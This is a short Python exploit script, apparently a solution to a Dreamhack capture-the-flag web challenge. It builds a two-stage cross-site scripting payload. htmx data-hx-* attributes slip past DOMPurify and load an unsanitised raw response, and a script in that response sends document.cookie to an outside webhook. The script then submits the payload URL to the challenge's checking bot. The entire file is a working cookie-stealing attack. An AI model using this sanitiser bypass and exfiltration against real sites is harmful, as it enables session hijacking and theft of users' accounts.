import base64
import json
import urllib.parse
import requests

def b64(obj):
    return base64.b64encode(json.dumps(obj).encode()).decode()

def build_payload(target, exfil):
    target = target.rstrip("/")

    # Stage 2: raw, unsanitized payload returned by ?mode=raw
    script_payload = f"<script>location.href=`{exfil}?c=${{encodeURIComponent(document.cookie)}}`</script>"

    # Stage 1: DOMPurify-safe trigger (data-* survives sanitization)
    raw_url = f"/?share={urllib.parse.quote(b64({"memo": script_payload}), safe='')}&mode=raw"
    trigger_html = f'<div id="x" data-hx-get="{raw_url}" data-hx-trigger="load" data-hx-swap="innerHTML" data-hx-target="this"></div>'

    final_url = f"{target}/?share={urllib.parse.quote(b64({"memo": trigger_html}), safe='')}"
    check_url = f"{target}/check?url={urllib.parse.quote(final_url, safe='')}"

    return check_url

url = 'http://host3.dreamhack.games:24022/'
webhook = 'https://awqbpbb.request.dreamhack.games'

payload = build_payload(url, webhook)

res = requests.get(payload)
print("> Sent payload")